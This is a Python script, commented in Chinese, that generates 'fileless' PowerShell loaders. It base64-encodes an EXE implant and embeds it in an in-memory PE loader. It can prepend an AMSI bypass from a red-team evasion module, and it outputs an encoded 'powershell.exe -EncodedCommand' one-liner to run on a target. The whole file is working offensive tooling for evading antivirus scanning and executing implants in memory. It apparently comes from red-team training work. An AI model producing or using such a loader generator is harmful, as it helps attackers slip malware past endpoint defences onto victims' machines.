import argparse
import base64
from pathlib import Path
from crto_red_team_assistant import Evasion

def build_loader(exe_path: Path, loader_script_path: Path, out_file: str, amsi_bypass: bool):
    """
    将 EXE 文件嵌入到 PowerShell 内存加载器中，并可选择性地加入 AMSI bypass。
    """
    # --- 1. 读取 EXE 文件 ---
    if not exe_path.exists():
        print(f"[-] 错误: EXE 植入物 '{exe_path}' 未找到。")
        print(f"[*] 请先运行 'python build_exe.py' 来生成植入物。")
        return
    
    print(f"[*] 正在读取 EXE 植入物字节: {exe_path}")
    exe_bytes = exe_path.read_bytes()
    b64_exe = base64.b64encode(exe_bytes).decode()
    
    # --- 2. 读取 PowerShell 加载器脚本 ---
    if not loader_script_path.exists():
        print(f"[-] 错误: PowerShell 加载器脚本 '{loader_script_path}' 未找到。")
        return
        
    print(f"[*] 正在读取 PowerShell 加载器: {loader_script_path}")
    loader_code = loader_script_path.read_text(encoding="utf-8")

    ps_script_parts = []

    # --- [新功能] 添加 AMSI Bypass ---
    if amsi_bypass:
        print("[*] 正在添加 AMSI Bypass...")
        evasion = Evasion()
        amsi_bypass_code = evasion.get_amsi_bypass_powershell()
        ps_script_parts.append(amsi_bypass_code)

    # --- 添加 PE 加载器逻辑 ---
    pe_loader_code = f"""
# 包含内存加载逻辑
{loader_code}

# Base64 编码的 EXE payload
$b64_exe = "{b64_exe}"
$pe_bytes = [System.Convert]::FromBase64String($b64_exe)

# 调用函数以在内存中执行
Invoke-PEInMemory -PEBytes $pe_bytes
"""
    ps_script_parts.append(pe_loader_code)

    # --- 组合并生成最终命令 ---
    final_ps_script = "; ".join(ps_script_parts)
    
    # --- 生成 EncodedCommand (保持不变) ---
    print("[*] 正在对最终的 PowerShell payload 进行 Base64 编码 (UTF-16LE)...")
    encoded_final_command = base64.b64encode(final_ps_script.encode('utf-16-le')).decode()
    
    final_command = f"powershell.exe -EncodedCommand {encoded_final_command}"
    
    # --- 5. 输出 ---
    if out_file:
        Path(out_file).write_text(final_command, encoding="utf-8")
        print("\n[+] 内存执行加载器已成功生成！")
        print(f"   - 文件: {out_file}")
        print(f"   - 在目标上执行 '{out_file}' 的内容来部署。")
    else:
        print("\n[+] 内存执行加载器已成功生成！")
        print("[*] 在目标上执行以下命令来实现'无文件'植入:")
        print("-" * 70)
        print(final_command)
        print("-" * 70)

def main():
    parser = argparse.ArgumentParser(
        description="高级 PowerShell '无文件' EXE 加载器生成器",
        formatter_class=argparse.RawTextHelpFormatter
    )
    parser.add_argument(
        "--exe-path",
        default="dist/implant.exe",
        help="要加载的 EXE 植入物的路径 (默认为: dist/implant.exe)。"
    )
    parser.add_argument(
        "--loader-script",
        default="scripts/Invoke-InMemoryExecution.ps1",
        help="PowerShell 内存加载脚本的路径 (默认为: scripts/Invoke-InMemoryExecution.ps1)。"
    )
    parser.add_argument(
        "--out",
        dest="out_file",
        default=None,
        help="输出文件名。如果未指定，则将 payload 直接打印到控制台。\n示例: --out fileless_loader.txt"
    )
    parser.add_argument(
        "--amsi-bypass", 
        action="store_true", 
        help="在 payload 中包含一个 AMSI bypass。"
    )
    
    args = parser.parse_args()
    
    build_loader(Path(args.exe_path), Path(args.loader_script), args.out_file, args.amsi_bypass)

if __name__ == "__main__":
    main()
